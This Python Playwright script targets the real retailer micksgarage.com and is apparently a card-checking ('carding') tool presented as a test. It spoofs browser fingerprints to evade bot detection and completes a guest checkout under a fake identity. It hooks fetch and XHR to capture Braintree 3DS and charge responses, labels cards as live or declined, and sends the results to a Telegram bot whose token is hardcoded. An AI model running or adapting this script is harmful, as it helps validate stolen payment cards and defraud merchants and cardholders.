#!/usr/bin/env python3
# ============================================================
#  micks_test.py — v4 — Final
#  Flow: open → add product → basket → Isle of Man → checkout →
#        guest checkout → secure checkout → card → charge
#  - addInitScript: network hooks persist across navigations
#  - capture charge response after /decline redirect
#  - anti-detect browser fingerprint
# ============================================================

import os
import re
import json
import time
import asyncio
import httpx
from datetime import datetime

from playwright.async_api import async_playwright

MICKS_URL = "https://www.micksgarage.com"
BASKET_URL = "https://www.micksgarage.com/en-gb/basket"

SCREENSHOT_DIR = "screenshots"

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

TEST_CARDS = [
    "5332810000000022|12|2029|123",
]

CUSTOMER = {
    "first_name": "Wafa",
    "last_name": "Bro",
    "email": "wafabro680@gmail.com",
    "phone": "+442013887682",
    "address1": "W45",
    "address2": "W56",
    "address3": "W467",
    "town": "Hfgu",
    "county": "Carifnia",
    "postcode": "E75 A78",
    "country_code": "IM",
    "country_name": "Isle of Man",
}

captured = {
    "payment_method_token": None,
    "nonce": None,
    "authorization_fingerprint": None,
    "df_reference_id": None,
    "lookup_response": None,
    "charge_response": None,
    "audit_response": None,
    "raw_token": None,
    "redirect_url": None,
}

log_entries = []


def log(msg):
    line = f"[MICKS] {msg}"
    print(line, flush=True)
    log_entries.append(line)


async def tg_send_text(text):
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            await client.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


async def tg_send_photo(path, caption=""):
    try:
        async with httpx.AsyncClient(timeout=60) as client:
            with open(path, "rb") as f:
                await client.post(
                    f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendPhoto",
                    files={"photo": f},
                    data={"chat_id": TG_CHAT_ID, "caption": caption[:1000]},
                )
    except Exception:
        pass


async def shot(page, name, caption=""):
    try:
        os.makedirs(SCREENSHOT_DIR, exist_ok=True)
        path = os.path.join(SCREENSHOT_DIR, f"{name}_{int(time.time())}.png")
        await page.screenshot(path=path, full_page=True)
        log(f"shot → {name}")
        await tg_send_photo(path, caption or name)
        return path
    except Exception as e:
        log(f"shot err: {e}")


INIT_SCRIPT = """
// ═══════════════════ ANTI-DETECT ═══════════════════
Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
Object.defineProperty(navigator, 'plugins', {get: () => [
    {name: 'Chrome PDF Plugin', filename: 'internal-pdf-viewer'},
    {name: 'Chrome PDF Viewer', filename: 'mhjfbmdgcfjbbpaeojofohoefgiehjai'},
    {name: 'Native Client', filename: 'internal-nacl-plugin'},
]});
Object.defineProperty(navigator, 'languages', {get: () => ['en-GB', 'en', 'en-US']});
Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
Object.defineProperty(navigator, 'platform', {get: () => 'Win32'});
Object.defineProperty(navigator, 'vendor', {get: () => 'Google Inc.'});

// webgl vendor/renderer spoof
try {
    const getParameter = WebGLRenderingContext.prototype.getParameter;
    WebGLRenderingContext.prototype.getParameter = function(param) {
        if (param === 37445) return 'Intel Inc.';
        if (param === 37446) return 'Intel Iris OpenGL Engine';
        return getParameter.call(this, param);
    };
} catch(e) {}

// ═══════════════════ NETWORK HOOKS — persist across navigation ═══════════════════
window.__micksCaptured = {
    requests: [],
    charge_response: null,
    lookup_response: null,
    raw_token: null,
    nonce: null,
    authorization_fingerprint: null,
    df_reference_id: null,
};

const _record = (type, method, url, body, status, response) => {
    try {
        window.__micksCaptured.requests.push({
            ts: Date.now(), type, method, url: url.substring(0, 300),
            body: body ? String(body).substring(0, 3000) : null,
            status, response: response ? String(response).substring(0, 3000) : null,
        });

        // 3DS lookup
        if (url.includes('/three_d_secure/lookup') && response) {
            window.__micksCaptured.lookup_response = response;
            try {
                const j = JSON.parse(response);
                if (j.paymentMethod) {
                    window.__micksCaptured.nonce = j.paymentMethod.nonce;
                }
            } catch(e){}
            console.log('[MICKS-HOOK] 3DS lookup captured');
        }

        // 3DS lookup request
        if (url.includes('/three_d_secure/lookup') && body) {
            try {
                const j = JSON.parse(body);
                window.__micksCaptured.authorization_fingerprint = j.authorizationFingerprint;
                window.__micksCaptured.df_reference_id = j.dfReferenceId;
            } catch(e){}
        }

        // raw token from payment_methods response
        if (url.includes('/payment_methods/tokencc_') && !url.includes('/three_d_secure')) {
            const m = url.match(/payment_methods\/(tokencc_[^\/]+)/);
            if (m) window.__micksCaptured.raw_token = m[1];
        }

        // charge
        if (url.includes('guestbraintreepostpayment') && response) {
            window.__micksCaptured.charge_response = response;
            try {
                const j = JSON.parse(response);
                window.__micksCaptured.payment_method_token = j.PaymentMethodToken;
            } catch(e){}
            console.log('[MICKS-HOOK] CHARGE RESPONSE captured');
        }
    } catch(e) {}
};

// fetch hook
const _origFetch = window.fetch;
window.fetch = function(...args) {
    const url = typeof args[0] === 'string' ? args[0] : (args[0] && args[0].url) || '';
    const method = (args[1] && args[1].method) || 'GET';
    const body = (args[1] && args[1].body) || null;
    return _origFetch.apply(this, args).then(async res => {
        let text = '';
        const ct = res.headers.get('content-type') || '';
        if (ct.includes('json') || ct.includes('text')) {
            try { const clone = res.clone(); text = await clone.text(); } catch(e){}
        }
        _record('FETCH', method, url, body, res.status, text);
        return res;
    });
};

// XHR hook
const _OrigXHR = window.XMLHttpRequest;
window.XMLHttpRequest = function() {
    const xhr = new _OrigXHR();
    const origOpen = xhr.open;
    const origSend = xhr.send;
    let _m = 'GET', _u = '';
    xhr.open = function(method, url) { _m = method; _u = url; return origOpen.apply(this, arguments); };
    xhr.send = function(body) {
        xhr.addEventListener('load', () => {
            _record('XHR', _m, _u, body, xhr.status, xhr.responseText);
        });
        return origSend.apply(this, arguments);
    };
    return xhr;
};
"""


async def main():
    await tg_send_text("🚀 Micks Garage v4 — anti-detect + persistent hooks")
    log("start")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=[
                "--no-sandbox", "--disable-setuid-sandbox",
                "--disable-dev-shm-usage", "--disable-gpu",
                "--disable-blink-features=AutomationControlled",
                "--window-size=1280,900",
                "--disable-web-security",
                "--disable-features=IsolateOrigins,site-per-process",
            ],
        )
        try:
            ctx = await browser.new_context(
                user_agent=(
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/139.0.0.0 Safari/537.36"
                ),
                viewport={"width": 1280, "height": 900},
                locale="en-GB",
                timezone_id="Europe/London",
                extra_http_headers={
                    "Accept-Language": "en-GB,en;q=0.9",
                },
            )
            await ctx.add_init_script(INIT_SCRIPT)
            page = await ctx.new_page()

            # ═══════════════════ PYTHON-SIDE HOOKS (also) ═══════════════════
            async def on_request(req):
                url = req.url
                try:
                    if "guestbraintreepostpayment" in url and req.method == "POST":
                        pd = req.post_data or ""
                        log(f"→ POST guestbraintreepostpayment")
                        if pd:
                            try:
                                j = json.loads(pd)
                                captured["payment_method_token"] = j.get("PaymentMethodToken")
                                log(f"  PaymentMethodToken: {captured['payment_method_token']}")
                            except Exception:
                                pass
                except Exception:
                    pass

            async def on_response(resp):
                url = resp.url
                try:
                    if "api.braintreegateway.com" in url and "/three_d_secure/lookup" in url:
                        txt = await resp.text()
                        log(f"← 3DS lookup: {resp.status}")
                        try:
                            j = json.loads(txt)
                            captured["lookup_response"] = j
                            pm = j.get("paymentMethod", {})
                            nonce = pm.get("nonce")
                            captured["nonce"] = nonce
                            tds = pm.get("threeDSecureInfo", {})
                            log(f"  nonce: {nonce}")
                            log(f"  3DS status: {tds.get('status')}")
                            log(f"  enrolled: {tds.get('enrolled')}")
                            log(f"  liabilityShifted: {tds.get('liabilityShifted')}")
                            await tg_send_text(
                                f"← 3DS lookup ({resp.status})\n"
                                f"nonce: {nonce}\n"
                                f"status: {tds.get('status')}\n"
                                f"enrolled: {tds.get('enrolled')}\n"
                                f"liabilityShifted: {tds.get('liabilityShifted')}"
                            )
                        except Exception:
                            pass

                    if "guestbraintreepostpayment" in url:
                        txt = await resp.text()
                        log(f"← charge: {resp.status}")
                        try:
                            j = json.loads(txt)
                            captured["charge_response"] = j
                            status = j.get("Status")
                            err = j.get("ErrorDetails", {})
                            ec = err.get("ErrorCode")
                            emsg = err.get("ErrorMessage")
                            tid = j.get("TransactionID")
                            oid = j.get("OrderID")
                            log(f"  Status: {status}")
                            log(f"  ErrorCode: {ec}")
                            log(f"  ErrorMessage: {emsg}")
                            log(f"  TransactionID: {tid}")
                            log(f"  OrderID: {oid}")
                            classified = classify_micks(status, ec, emsg)
                            log(f"  → {classified}")
                            await tg_send_text(
                                f"← charge ({resp.status})\n"
                                f"Status: {status}\n"
                                f"ErrorCode: {ec}\n"
                                f"ErrorMessage: {emsg}\n"
                                f"TransactionID: {tid}\n"
                                f"OrderID: {oid}\n"
                                f"→ {classified}"
                            )
                        except Exception:
                            pass

                    if "/audit" in url and "micksgarage" in url:
                        txt = await resp.text()
                        captured["audit_response"] = txt[:500]
                        log(f"← audit: {resp.status}")

                except Exception:
                    pass

            page.on("request", on_request)
            page.on("response", on_response)

            # ═══════════════════ STEP 1: OPEN + ADD PRODUCT ═══════════════════
            log("opening micksgarage.com")
            await page.goto(MICKS_URL, wait_until="domcontentloaded", timeout=60000)
            await page.wait_for_timeout(3000)

            # close cookie banner
            try:
                for sel in ['button:has-text("ACCEPT ALL")', 'button:has-text("Accept All")', 'button:has-text("Accept")']:
                    btn = page.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click()
                        await page.wait_for_timeout(1000)
                        break
            except Exception:
                pass

            log("searching product...")
            try:
                search = page.locator('input[type="search"], input[placeholder*="Search" i]').first
                if await search.count() > 0:
                    await search.click()
                    await search.fill("Gripster Skins Thick Orange Nitrile Gloves")
                    await search.press("Enter")
                    await page.wait_for_timeout(4000)
            except Exception as e:
                log(f"search err: {e}")

            try:
                product = page.locator('a:has-text("Gripster Skins Thick Orange Nitrile Gloves")').first
                if await product.count() > 0:
                    await product.click()
                    await page.wait_for_timeout(4000)
            except Exception as e:
                log(f"product err: {e}")

            try:
                add_btn = page.locator('button:has-text("Add")').first
                if await add_btn.count() > 0:
                    await add_btn.click()
                    await page.wait_for_timeout(3000)
                    log("✓ added to basket")
            except Exception as e:
                log(f"add err: {e}")

            # ═══════════════════ STEP 2: BASKET → ISLE OF MAN ═══════════════════
            log("going to basket")
            await page.goto(BASKET_URL, wait_until="domcontentloaded", timeout=30000)
            await page.wait_for_timeout(3000)

            log("changing shipping to Isle of Man")
            try:
                change_btn = page.locator('a:has-text("Change Shipping Country"), button:has-text("Change Shipping Country")').first
                if await change_btn.count() > 0:
                    await change_btn.click()
                    await page.wait_for_timeout(2000)
                dropdowns = page.locator('select')
                count = await dropdowns.count()
                for i in range(count):
                    d = dropdowns.nth(i)
                    try:
                        options = await d.locator('option').all_inner_texts()
                        if any("Isle of Man" in o for o in options):
                            await d.select_option(label="Isle of Man")
                            await page.wait_for_timeout(2000)
                            log("✓ shipping = Isle of Man")
                            break
                    except Exception:
                        continue
                confirm = page.locator('button:has-text("Confirm"), button:has-text("Save"), button:has-text("Update")').first
                if await confirm.count() > 0:
                    await confirm.click()
                    await page.wait_for_timeout(2000)
            except Exception as e:
                log(f"shipping change err: {e}")

            await shot(page, "01_basket", "01 — Basket (Isle of Man)")

            # ═══════════════════ STEP 3: CHECKOUT → GUEST CHECKOUT MODAL ═══════════════════
            log("clicking Checkout")
            try:
                checkout_btn = page.locator('button:has-text("Checkout"), a:has-text("Checkout")').first
                if await checkout_btn.count() > 0:
                    await checkout_btn.click()
                    log("✓ clicked Checkout")
            except Exception as e:
                log(f"checkout click err: {e}")

            await page.wait_for_timeout(3000)
            await shot(page, "02_modal", "02 — Modal (Guest Checkout)")

            # guest checkout
            log("clicking Guest Checkout")
            guest_clicked = False
            for sel in [
                'button:has-text("Guest Checkout")',
                'button:has-text("Guest checkout")',
                'button:has-text("GUEST CHECKOUT")',
                'a:has-text("Guest Checkout")',
                'a:has-text("Guest checkout")',
                '[class*="guest"] button',
                'button[id*="guest" i]',
            ]:
                try:
                    btn = page.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click()
                        log(f"✓ clicked: {sel}")
                        guest_clicked = True
                        break
                except Exception:
                    continue

            if not guest_clicked:
                try:
                    found = await page.evaluate("""() => {
                        const all = document.querySelectorAll('button, a, div[role="button"]');
                        for (const el of all) {
                            const t = (el.innerText || el.textContent || '').trim().toLowerCase();
                            if (t.includes('guest') && t.includes('checkout')) {
                                el.click();
                                return true;
                            }
                        }
                        return false;
                    }""")
                    if found:
                        log("✓ clicked Guest Checkout (js)")
                        guest_clicked = True
                except Exception:
                    pass

            if not guest_clicked:
                log("❌ Guest Checkout button not found")
                await tg_send_text("❌ Guest Checkout button not found")
                await shot(page, "02_no_guest", "02 — no guest button")
                return

            await page.wait_for_timeout(5000)
            await shot(page, "03_secure_checkout", "03 — Secure Checkout")

            # ═══════════════════ STEP 4: FILL FORM ═══════════════════
            log("filling form")
            async def fill_field(selectors, value):
                for sel in selectors:
                    try:
                        loc = page.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await page.wait_for_timeout(100)
                            await loc.fill(value)
                            await page.wait_for_timeout(100)
                            return True
                    except Exception:
                        continue
                return False

            await fill_field(['input[name="FirstName"]', 'input[placeholder*="First" i]'], CUSTOMER["first_name"])
            await fill_field(['input[name="LastName"]', 'input[placeholder*="Last" i]'], CUSTOMER["last_name"])
            await fill_field(['input[name="Email"]', 'input[type="email"]'], CUSTOMER["email"])
            await fill_field(['input[name="ConfirmEmail"]', 'input[placeholder*="Confirm" i]'], CUSTOMER["email"])
            await fill_field(['input[name="Phone"]', 'input[type="tel"]'], CUSTOMER["phone"])
            await fill_field(['input[name="Address1"]', 'input[placeholder*="Address line 1" i]'], CUSTOMER["address1"])
            await fill_field(['input[name="Address2"]', 'input[placeholder*="Address line 2" i]'], CUSTOMER["address2"])
            await fill_field(['input[name="Address3"]', 'input[placeholder*="Address line 3" i]'], CUSTOMER["address3"])
            await fill_field(['input[name="Town"]', 'input[placeholder*="Town" i]'], CUSTOMER["town"])
            await fill_field(['input[name="County"]', 'input[placeholder*="County" i]'], CUSTOMER["county"])
            await fill_field(['input[name="PostCode"]', 'input[placeholder*="Post" i]'], CUSTOMER["postcode"])
            await page.wait_for_timeout(1500)

            # select card payment method
            log("selecting Card payment method")
            try:
                for sel in ['button:has-text("Card")', 'label:has-text("Card")', 'div:has-text("Card")', 'input[value="Card"]']:
                    btn = page.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click()
                        await page.wait_for_timeout(2000)
                        log(f"✓ selected: {sel}")
                        break
            except Exception as e:
                log(f"card select err: {e}")

            await shot(page, "04_form_filled", "04 — Form filled + Card selected")

            # ═══════════════════ STEP 5: WAIT FOR BRAINTREE DROP-IN ═══════════════════
            log("waiting for Braintree Drop-in")
            bt_frame = None
            for _ in range(40):
                for f in page.frames:
                    fu = f.url or ""
                    if "braintree" in fu or "payments.braintree-api.com" in fu:
                        bt_frame = f
                        log(f"✓ Braintree frame: {fu[:120]}")
                        break
                if bt_frame:
                    break
                await page.wait_for_timeout(500)

            if not bt_frame:
                log("no braintree iframe — looking for card input")
                for sel in ['input[name*="card" i]', 'input[placeholder*="Card" i]', 'input[autocomplete="cc-number"]']:
                    try:
                        loc = page.locator(sel).first
                        if await loc.count() > 0:
                            bt_frame = page
                            log(f"✓ card input: {sel}")
                            break
                    except Exception:
                        continue

            await shot(page, "05_braintree", "05 — Braintree Drop-in")

            # ═══════════════════ STEP 6: FILL CARD ═══════════════════
            if bt_frame:
                card_full = TEST_CARDS[0]
                parts = card_full.split("|")
                cc, mm, yy, cvv = parts[0], parts[1], parts[2][-2:], parts[3]
                log(f"filling card: {cc[:6]}****{cc[-4:]}")

                async def fill_card(selectors, value):
                    for sel in selectors:
                        try:
                            loc = bt_frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click()
                                await page.wait_for_timeout(200)
                                await page.keyboard.press("Control+A")
                                await page.keyboard.press("Delete")
                                await page.keyboard.type(value, delay=80)
                                await page.keyboard.press("Tab")
                                await page.wait_for_timeout(300)
                                return True
                        except Exception:
                            continue
                    return False

                await fill_card(['input[name="credit-card-number"]', 'input[autocomplete="cc-number"]',
                                'input[name*="card" i]', '#credit-card-number'], cc)
                await fill_card(['input[name="expiration"]', 'input[name="expiration-date"]',
                                'input[autocomplete="cc-exp"]', '#expiration'], f"{mm}/{yy}")
                await fill_card(['input[name="cvv"]', 'input[name="cvc"]',
                                'input[autocomplete="cc-csc"]', '#cvv'], cvv)
                await page.wait_for_timeout(1000)
                await shot(page, "06_card_filled", "06 — Card filled")

            # ═══════════════════ STEP 7: PLACE ORDER ═══════════════════
            log("clicking Place Order")
            try:
                for sel in [
                    'button:has-text("Place Order")',
                    'button:has-text("Place order")',
                    'button:has-text("Pay Now")',
                    'button:has-text("Pay now")',
                    'button:has-text("Complete Order")',
                    'button:has-text("Buy Now")',
                    'button[type="submit"]',
                ]:
                    pay_btn = page.locator(sel).first
                    if await pay_btn.count() > 0:
                        await pay_btn.click()
                        log(f"✓ clicked: {sel}")
                        break
            except Exception as e:
                log(f"pay err: {e}")

            # ═══════════════════ STEP 8: WAIT FOR 3DS + CHARGE + REDIRECT ═══════════════════
            log("waiting for 3DS + charge (up to 120s)...")
            await tg_send_text("⏳ waiting for 3DS + charge...")
            await page.wait_for_timeout(20000)
            await shot(page, "07_after_pay", "07 — After pay")
            await page.wait_for_timeout(20000)

            # try to read captured from window (if same page context)
            try:
                page_data = await page.evaluate("() => window.__micksCaptured || null")
                if page_data:
                    log(f"✓ window.__micksCaptured available")
                    # update captured
                    if page_data.get("charge_response") and not captured["charge_response"]:
                        captured["charge_response"] = json.loads(page_data["charge_response"]) if isinstance(page_data["charge_response"], str) else page_data["charge_response"]
                    if page_data.get("lookup_response") and not captured["lookup_response"]:
                        captured["lookup_response"] = json.loads(page_data["lookup_response"]) if isinstance(page_data["lookup_response"], str) else page_data["lookup_response"]
                    if page_data.get("nonce") and not captured["nonce"]:
                        captured["nonce"] = page_data["nonce"]
                    if page_data.get("payment_method_token") and not captured["payment_method_token"]:
                        captured["payment_method_token"] = page_data["payment_method_token"]
            except Exception as e:
                log(f"window.__micksCaptured err: {e}")

            cur_url = page.url or ""
            captured["redirect_url"] = cur_url
            log(f"page url: {cur_url[:200]}")
            await shot(page, "08_final", "08 — Final page")

            # ═══════════════════ FINAL ═══════════════════
            charge = captured["charge_response"] if isinstance(captured["charge_response"], dict) else {}
            summary = {
                "payment_method_token": captured["payment_method_token"],
                "nonce": captured["nonce"],
                "authorization_fingerprint": str(captured["authorization_fingerprint"])[:50] + "..." if captured["authorization_fingerprint"] else None,
                "df_reference_id": captured["df_reference_id"],
                "charge_status": charge.get("Status"),
                "charge_error_code": charge.get("ErrorDetails", {}).get("ErrorCode") if charge else None,
                "charge_error_message": charge.get("ErrorDetails", {}).get("ErrorMessage") if charge else None,
                "transaction_id": charge.get("TransactionID") if charge else None,
                "order_id": charge.get("OrderID") if charge else None,
                "redirect_url": captured["redirect_url"],
            }
            log(f"FINAL: {json.dumps(summary, indent=2)}")
            await tg_send_text(f"=== FINAL ===\n{json.dumps(summary, indent=2)}")

            if charge:
                classified = classify_micks(charge.get("Status"), charge.get("ErrorDetails", {}).get("ErrorCode"), charge.get("ErrorDetails", {}).get("ErrorMessage"))
                log(f"CLASSIFIED: {classified}")
                await tg_send_text(f"🎯 RESULT: {classified}")

            await tg_send_text("✅ Test complete")

        except Exception as e:
            log(f"❌ exception: {e}")
            await tg_send_text(f"❌ Exception: {e}")
        finally:
            await browser.close()


def classify_micks(status, error_code, error_msg):
    msg = (error_msg or "").lower()
    ec = error_code or 0

    if status == 1:
        return "CHARGE — approved"
    if ec == 0 and "three_d_secure" in msg:
        return "DECLINED — 3DS Failed"
    if ec == 1011 or "fraudulent" in msg:
        return "DECLINED — Fraud Rejected"
    if ec == 2044 or "call issuer" in msg:
        return "DECLINED — Call Issuer"
    if "insufficient" in msg:
        return "LIVE — Insufficient Funds"
    if status == 2:
        return f"DECLINED — {error_msg or 'Declined'}"
    return f"ERROR — {error_msg or f'Status {status}'}"


if __name__ == "__main__":
    asyncio.run(main())
